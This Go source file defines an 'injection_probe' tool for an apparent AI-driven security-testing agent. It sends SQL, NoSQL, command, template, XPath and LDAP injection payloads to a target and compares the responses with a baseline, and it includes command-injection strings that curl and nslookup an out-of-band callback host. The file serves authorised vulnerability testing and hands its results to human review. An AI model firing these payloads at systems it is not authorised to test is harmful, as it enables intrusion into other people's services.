package agent

import (
	"context"
	"encoding/json"
	"fmt"
	"net/url"
	"regexp"
	"strings"

	actool "github.com/Autumn-27/norma/tool"
)

// Injection probe payload families. Each candidate carries the technique it
// tests and the concrete success marker the observer looks for; the observer
// only reports differences, never a finding.
const (
	injectionSQL     = "sql"
	injectionNoSQL   = "nosql"
	injectionCommand = "command"
	injectionSSTI    = "ssti"
	injectionXPath   = "xpath"
	injectionLDAP    = "ldap"
)

var injectionTypes = []string{injectionSQL, injectionNoSQL, injectionCommand, injectionSSTI, injectionXPath, injectionLDAP}

// injectionCandidate is one payload and the signal it can produce.
type injectionCandidate struct {
	ID          string
	Value       string
	Technique   string
	Marker      string
	ExpectDelay bool
	Pair        string
	Note        string
}

// injectionObservation extends the HTTP observation with the comparisons that
// need request-level context (timing against the baseline).
type injectionObservation struct {
	httpProbeObservation
	Candidate injectionCandidate
	DeltaMS   int64
}

var injectionErrorPattern = regexp.MustCompile(`(?i)(you have an error in your sql syntax|warning:\s*mysql|pg_query\(\)|postgresql.*error|unclosed quotation mark|quoted string not properly terminated|ora-[0-9]{5}|syntax error at or near|odbc sql server driver|sqlstate|microsoft oledb|invalid query|invalid xpath|ldap.*(error|invalid))`)

// injectionProbe performs a baseline request and a bounded set of payload
// requests through http_request, then reports observable differences. It never
// writes a finding: a status change, an error string or a delay is evidence to
// be verified, not a confirmed vulnerability.
func (t *ToolSet) injectionProbe() actool.CoreTool {
	return writeTool("injection_probe",
		"对单个入口做注入验证：先发基线请求，再依次发送所选类型（sql/nosql/command/ssti/xpath/ldap）的候选载荷，输出状态码、响应长度、正文指纹、时间差、错误特征与证据引用。SQL覆盖布尔盲注/时间盲注/报错注入/联合查询四类信号，命令注入覆盖回显、时间差与 OAST回调（把 oast_generate的回调地址传给 oast_callback即可复用）。请求全部走 http_request的代理、Cookie、凭据注入与出站门禁。不自动生成 finding；verdict只使用 unassessed/control_consistent/not_proven，信号需要人工复核后再决定是否上报。",
		obj(map[string]any{
			"url":            str("入口完整 URL，必须 http://或 https://开头"),
			"method":         str("HTTP方法，默认 GET"),
			"param":          str("注入点参数名，默认 q"),
			"injection_type": map[string]any{"type": "string", "enum": injectionTypes, "description": "注入类型"},
			"baseline_value": str("可选：基线请求使用的参数值，默认 artex-baseline；应选择业务正常值以便对照"),
			"body_format":    map[string]any{"type": "string", "enum": []string{"auto", "form", "json"}, "default": "auto", "description": "请求体格式：auto=GET/HEAD用查询参数、其它方法用表单；form/json显式指定；body_template非空时以模板为准"},
			"body_template":  str("可选：请求体模板，必须包含 {{payload}}占位符；用于 JSON/XML/多参数注入点"),
			"headers":        map[string]any{"type": "object", "description": "附加请求头"},
			"session":        str("Cookie会话名，默认 injection-probe；需要登录态时显式指定已有会话"),
			"credential_id":  idp("可选：任务凭据 id"),
			"pivot":          str("跳板名称（可选）"),
			"timeout_sec":    intp("单次请求超时秒数，默认15，最大60"),
			"time_delta_ms":  intp("时间盲注判定阈值毫秒，默认3000"),
			"oast_callback":  str("可选：oast_generate返回的 HTTP callback_url；命令注入会增加带外回调载荷"),
			"max_payloads":   intp("最多发送的载荷数，默认8，最大8"),
		}, "url", "injection_type"),
		func(ctx context.Context, in json.RawMessage) (actool.Result, error) {
			var a struct {
				URL           string         `json:"url"`
				Method        string         `json:"method"`
				Param         string         `json:"param"`
				InjectionType string         `json:"injection_type"`
				BaselineValue string         `json:"baseline_value"`
				BodyFormat    string         `json:"body_format"`
				BodyTemplate  string         `json:"body_template"`
				Headers       map[string]any `json:"headers"`
				Session       string         `json:"session"`
				CredentialID  int64          `json:"credential_id"`
				Pivot         string         `json:"pivot"`
				TimeoutSec    int            `json:"timeout_sec"`
				TimeDeltaMS   int            `json:"time_delta_ms"`
				OASTCallback  string         `json:"oast_callback"`
				MaxPayloads   int            `json:"max_payloads"`
			}
			if err := json.Unmarshal(in, &a); err != nil {
				return actool.Errorf("injection_probe参数不是合法 JSON：" + err.Error()), nil
			}
			target, err := parseHTTPURL(strings.TrimSpace(a.URL))
			if err != nil {
				return actool.Errorf(err.Error()), nil
			}
			injectionType := strings.ToLower(strings.TrimSpace(a.InjectionType))
			if injectionType == "" {
				return actool.Errorf("injection_type必填：sql/nosql/command/ssti/xpath/ldap"), nil
			}
			candidates := buildInjectionCandidates(injectionType, strings.TrimSpace(a.OASTCallback))
			if len(candidates) == 0 {
				return actool.Errorf(fmt.Sprintf("未知注入类型 %q；可用 sql/nosql/command/ssti/xpath/ldap", injectionType)), nil
			}
			maxPayloads := a.MaxPayloads
			if maxPayloads <= 0 {
				maxPayloads = 8
			}
			if maxPayloads > 8 {
				maxPayloads = 8
			}
			if len(candidates) > maxPayloads {
				candidates = candidates[:maxPayloads]
			}
			method := strings.ToUpper(strings.TrimSpace(a.Method))
			if method == "" {
				method = "GET"
			}
			param := strings.TrimSpace(a.Param)
			if param == "" {
				param = "q"
			}
			baselineValue := strings.TrimSpace(a.BaselineValue)
			if baselineValue == "" {
				baselineValue = "artex-baseline"
			}
			session := sanitizeSession(a.Session)
			if session == "" || session == "none" {
				session = "injection-probe"
			}
			timeDelta := a.TimeDeltaMS
			if timeDelta <= 0 {
				timeDelta = 3000
			}
			buildPayload := func(value string) map[string]any {
				payload := map[string]any{
					"url": target.String(), "method": method, "session": session,
					"timeout_sec": a.TimeoutSec, "pivot": strings.TrimSpace(a.Pivot),
				}
				if len(a.Headers) > 0 {
					payload["headers"] = a.Headers
				}
				if a.CredentialID > 0 {
					payload["credential_id"] = a.CredentialID
				}
				template := strings.TrimSpace(a.BodyTemplate)
				switch {
				case template != "":
					payload["body"] = strings.ReplaceAll(template, "{{payload}}", value)
				case method == "GET" || method == "HEAD":
					payload["query"] = map[string]string{param: value}
				default:
					format := strings.ToLower(strings.TrimSpace(a.BodyFormat))
					if format == "json" {
						payload["json"] = map[string]string{param: value}
					} else {
						payload["body"] = param + "=" + url.QueryEscape(value)
						payload["headers"] = mergeHeaderMap(a.Headers, "Content-Type", "application/x-www-form-urlencoded")
					}
				}
				return payload
			}

			baseline := t.callHTTPProbe(ctx, buildPayload(baselineValue), "inject-baseline")
			out := map[string]any{
				"dimension": DimensionInjection,
				"url":       target.String(), "method": method, "param": param,
				"injection_type": injectionType,
				"baseline":       baseline.output(),
				"note":           "injection_probe只比较基线与载荷的可观测差异，不自动生成 finding",
			}
			if baseline.Error != "" {
				out["verdict"] = "unassessed"
				out["reason"] = "基线请求失败或没有有效响应，无法建立对照：" + baseline.Error
				return jsonResult(out)
			}

			observations := make([]injectionObservation, 0, len(candidates))
			for _, candidate := range candidates {
				obs := t.callHTTPProbe(ctx, buildPayload(candidate.Value), "inject-"+candidate.ID)
				delta := obs.ElapsedMS - baseline.ElapsedMS
				observations = append(observations, injectionObservation{
					httpProbeObservation: obs, Candidate: candidate, DeltaMS: delta,
				})
			}

			comparisons := make([]map[string]any, 0, len(observations))
			signals := make([]map[string]any, 0, 4)
			refs := append([]string(nil), baseline.EvidenceRefs...)
			byPair := map[string]injectionObservation{}
			for _, obs := range observations {
				entry := obs.output()
				entry["payload_id"] = obs.Candidate.ID
				entry["technique"] = obs.Candidate.Technique
				entry["delta_ms_vs_baseline"] = obs.DeltaMS
				entry["value"] = obs.Candidate.Value
				comparisons = append(comparisons, entry)
				for _, ref := range obs.EvidenceRefs {
					refs = appendUniqueString(refs, ref)
				}
				if obs.Error != "" {
					continue
				}
				if obs.Candidate.Pair != "" {
					byPair[obs.Candidate.Pair] = obs
				}
				signal := injectionSignalFor(obs, baseline, timeDelta)
				if signal == "" {
					continue
				}
				signalEntry := map[string]any{
					"payload_id": obs.Candidate.ID, "technique": obs.Candidate.Technique,
					"kind": signal, "delta_ms_vs_baseline": obs.DeltaMS,
					"status": obs.Status, "body_sha256": obs.BodyHash,
					"evidence_refs": obs.EvidenceRefs,
				}
				if obs.Candidate.Marker != "" {
					signalEntry["marker"] = obs.Candidate.Marker
				}
				signals = append(signals, signalEntry)
			}
			// Boolean blind: a true/false payload pair that distinguishes the
			// responses while both requests still succeed is one signal, not two.
			if trueObs, ok := byPair["boolean_true"]; ok {
				if falseObs, ok := byPair["boolean_false"]; ok && trueObs.Error == "" && falseObs.Error == "" {
					if trueObs.Status != falseObs.Status || trueObs.BodyHash != falseObs.BodyHash {
						signals = append(signals, map[string]any{
							"payload_id": "boolean-pair", "technique": "boolean",
							"kind": "boolean_difference", "status": map[string]int{"true": trueObs.Status, "false": falseObs.Status},
							"body_sha256":   map[string]string{"true": trueObs.BodyHash, "false": falseObs.BodyHash},
							"evidence_refs": append(append([]string{}, trueObs.EvidenceRefs...), falseObs.EvidenceRefs...),
							"note":          "布尔对差异可能来自页面动态内容；需人工复核响应语义",
						})
					}
				}
			}

			verdict := "control_consistent"
			reason := "载荷响应与基线没有稳定差异"
			if len(signals) > 0 {
				verdict = "not_proven"
				reason = "观察到差异或执行特征；需要人工复核并补齐可回查证据后才能上报"
			} else if allPayloadsFailed(observations) {
				verdict = "unassessed"
				reason = "全部载荷请求失败，无法比较"
			}
			out["comparisons"] = comparisons
			out["signals"] = signals
			out["signal_count"] = len(signals)
			out["verdict"] = verdict
			out["reason"] = reason
			out["time_delta_threshold_ms"] = timeDelta
			if strings.TrimSpace(a.OASTCallback) != "" {
				out["oast_callback"] = strings.TrimSpace(a.OASTCallback)
				out["oast_next_step"] = "用 oast_poll检查该回调 token是否收到来自目标的请求；命中才构成带外证据"
			}
			refs = limitEvidenceRefs(refs, 16)
			out["evidence_refs"] = refs
			return jsonResult(out)
		})
}

// injectionSignalFor returns the strongest observable signal for one payload.
// Timing requires the payload's technique to declare a delay so an ordinary
// slow response is not labeled as time-based injection.
func injectionSignalFor(obs injectionObservation, baseline httpProbeObservation, timeDelta int) string {
	if obs.Candidate.Marker != "" && strings.Contains(obs.Body, obs.Candidate.Marker) && !strings.Contains(baseline.Body, obs.Candidate.Marker) {
		return "echo_marker"
	}
	if matched := injectionErrorPattern.FindString(obs.Body); matched != "" && !injectionErrorPattern.MatchString(baseline.Body) {
		return "error_signature"
	}
	if obs.Candidate.ExpectDelay && obs.DeltaMS >= int64(timeDelta) {
		return "time_delta"
	}
	return ""
}

func allPayloadsFailed(observations []injectionObservation) bool {
	if len(observations) == 0 {
		return true
	}
	for _, obs := range observations {
		if obs.Error == "" && obs.Status > 0 {
			return false
		}
	}
	return true
}

// limitEvidenceRefs keeps the first limit distinct, non-empty references.
func limitEvidenceRefs(refs []string, limit int) []string {
	out := make([]string, 0, min(len(refs), limit))
	seen := make(map[string]bool, len(refs))
	for _, ref := range refs {
		if ref == "" || seen[ref] {
			continue
		}
		seen[ref] = true
		out = append(out, ref)
		if len(out) >= limit {
			break
		}
	}
	return out
}

func mergeHeaderMap(headers map[string]any, key, value string) map[string]any {
	out := make(map[string]any, len(headers)+1)
	for k, v := range headers {
		out[k] = v
	}
	for existing := range out {
		if strings.EqualFold(existing, key) {
			return out
		}
	}
	out[key] = value
	return out
}

// oastHost extracts the host from the oast_generate callback URL for DNS
// payloads; an unparseable value is used verbatim.
func oastHost(callback string) string {
	callback = strings.TrimSpace(callback)
	if u, err := url.Parse(callback); err == nil && u.Hostname() != "" {
		return u.Hostname()
	}
	return callback
}

// buildInjectionCandidates returns the bounded payload set for one type.
func buildInjectionCandidates(injectionType, oastCallback string) []injectionCandidate {
	var out []injectionCandidate
	add := func(id, value, technique, marker string, delay bool, pair, note string) {
		out = append(out, injectionCandidate{
			ID: id, Value: value, Technique: technique, Marker: marker,
			ExpectDelay: delay, Pair: pair, Note: note,
		})
	}
	switch injectionType {
	case injectionSQL:
		add("sql-boolean-true", `' AND '1'='1`, "boolean", "", false, "boolean_true", "")
		add("sql-boolean-false", `' AND '1'='2`, "boolean", "", false, "boolean_false", "")
		add("sql-time-mysql", `' AND SLEEP(3)-- `, "time", "", true, "", "MySQL时间盲注")
		add("sql-time-postgres", `'; SELECT pg_sleep(3)-- `, "time", "", true, "", "PostgreSQL时间盲注")
		add("sql-time-mssql", `'; WAITFOR DELAY '0:0:3'-- `, "time", "", true, "", "SQL Server时间盲注")
		add("sql-error", `'`, "error", "", false, "", "报错注入：观察数据库错误信息")
		add("sql-union", `' UNION SELECT 'ARTEXUNION'-- `, "union", "ARTEXUNION", false, "", "联合查询：观察标记是否回显")
	case injectionNoSQL:
		add("nosql-ne", `{"$ne":null}`, "operator", "", false, "", "MongoDB查询操作符注入")
		add("nosql-or", `' || '1'=='1`, "boolean", "", false, "", "NoSQL布尔注入")
		add("nosql-return", `;return true`, "operator", "", false, "", "服务端JavaScript返回值注入")
		add("nosql-bracket", `[$ne]=1`, "operator", "", false, "", "参数名操作符注入；需要目标把参数展开为对象")
	case injectionCommand:
		// The echo markers keep the payload text distinct from the marker a
		// successful command prints, so reflection alone does not look like execution.
		add("cmd-semicolon", `;echo ARTE''XCMD`, "echo", "ARTEXCMD", false, "", "命令分隔符回显")
		add("cmd-pipe", `|echo ARTE''XCMD`, "echo", "ARTEXCMD", false, "", "管道回显")
		add("cmd-subshell", `$(echo ARTE''XCMD)`, "echo", "ARTEXCMD", false, "", "子命令回显")
		add("cmd-backtick", "`echo ARTE''XCMD`", "echo", "ARTEXCMD", false, "", "反引号回显")
		add("cmd-time", ";sleep\t3", "time", "", true, "", "时间差判定")
		if strings.TrimSpace(oastCallback) != "" {
			add("cmd-oast-curl", `;curl -s `+strings.TrimSpace(oastCallback), "oast", "", false, "", "目标若可出网会回连 oast_generate的地址")
			add("cmd-oast-nslookup", `;nslookup `+oastHost(oastCallback), "oast", "", false, "", "DNS回连；需要目标可解析外部域名")
		}
	case injectionSSTI:
		add("ssti-double-brace", `{{7*7}}`, "math", "49", false, "", "模板表达式求值")
		add("ssti-dollar", `${7*7}`, "math", "49", false, "", "JSP/Spring表达式")
		add("ssti-erb", `<%=7*7 %>`, "math", "49", false, "", "ERB表达式")
		add("ssti-hash", `#{7*7}`, "math", "49", false, "", "Ruby表达式")
		add("ssti-string", `{{'ARTE'+'X'}}`, "string", "ARTEX", false, "", "字符串常量拼接回显")
	case injectionXPath:
		add("xpath-or", `' or '1'='1`, "boolean", "", false, "", "XPath布尔注入")
		add("xpath-true", `x' or1=1 or 'x'='x`, "boolean", "", false, "", "XPath恒真条件")
		add("xpath-union", `'] | //* | //*['`, "union", "", false, "", "XPath节点集注入")
	case injectionLDAP:
		add("ldap-wildcard", `*)(uid=*)`, "boolean", "", false, "", "LDAP过滤器注入")
		add("ldap-or", `*)(|(uid=*)`, "boolean", "", false, "", "LDAP OR过滤器")
		add("ldap-admin", `admin*`, "wildcard", "", false, "", "通配符匹配")
	}
	return out
}
